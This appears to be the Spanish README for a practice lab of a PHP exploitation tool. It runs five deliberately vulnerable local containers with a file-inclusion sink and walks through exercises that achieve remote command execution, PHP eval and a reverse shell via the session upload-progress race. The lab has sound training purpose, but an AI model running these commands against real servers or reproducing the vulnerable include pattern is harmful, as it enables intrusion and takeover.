# Laboratorio

Cinco contenedores para probar la cadena y sus fallos, sin salir de
`127.0.0.1`.

```bash
scripts/lab-up.sh          # los cinco (o: scripts/lab-up.ps1 en Windows)
scripts/lab-down.sh
```

| Servicio | Puerto | Qué es |
|---|---|---|
| `lab` | 8181 | `session_start()` e `include($_GET['page'])`. La cadena entra |
| `cleanup-off` | 8182 | Igual, con `session.upload_progress.cleanup = Off` |
| `request` | 8184 | Sink por `$_REQUEST` y cookie: `--where post` y `--where cookie` |
| `no-lfi` | 8183 | Router que ignora los parámetros: `diagnose` debe decir `none` |
| `hardened` | 8185 | `disable_functions` apaga `system` y compañía: solo entra `--php` |

`lab` y `no-lfi` son el antes y el después: el primero demuestra que el
protocolo funciona, el segundo que no se dispara a ciegas. `hardened` es la
prueba de que el hook `p` del stub (eval) sobrevive cuando no hay shell.

## Ejercicios

```bash
# 1. La cadena completa, sin --lfi-param: la descubre diagnose
python3 phpwn.py exploit http://127.0.0.1:8181/ -c 'id; uname -a'

# 2. Ver la matriz y no lanzar nada
python3 phpwn.py diagnose http://127.0.0.1:8181/ --max-params 6

# 3. Un router sin sink: sale 1 y con pistas
python3 phpwn.py diagnose http://127.0.0.1:8183/

# 4. Sink por cuerpo o cookie
python3 phpwn.py exploit http://127.0.0.1:8184/ --where post -c 'id'
python3 phpwn.py exploit http://127.0.0.1:8184/ --where cookie -c 'id'

# 5. Fichero que sobrevive: cleanup Off
python3 phpwn.py exploit http://127.0.0.1:8182/ --lfi-param page -c 'id'

# 6. Sin shell del sistema: eval puro con --php
python3 phpwn.py exploit http://127.0.0.1:8185/ --php 'echo get_current_user();'

# 7. Reverse shell contra el laboratorio (en otra terminal no hace falta)
python3 phpwn.py revshell http://127.0.0.1:8181/ --lport 4444

# 8. Qué se manda, sin escribir
python3 phpwn.py exploit http://127.0.0.1:8181/ --dry-run
```

## Requisitos

- Docker con `docker compose`.
- Los puertos 8181-8185 libres.

Los contenedores llevan `LAB_MODE=true`: si copias `index.php` a otro Apache
sin esa variable, responde 403 para no quedar expuesto.

## Sin Docker

Cualquier Apache con `mod_php` sirve. Lo importante:

- `session.upload_progress.enabled = On`
- `session.save_path` en un directorio escribible
- el `include($_GET['page'])` de `index.php`

Con `php -S` no hay carrera: el servidor lee el cuerpo entero antes de
ejecutar el script.
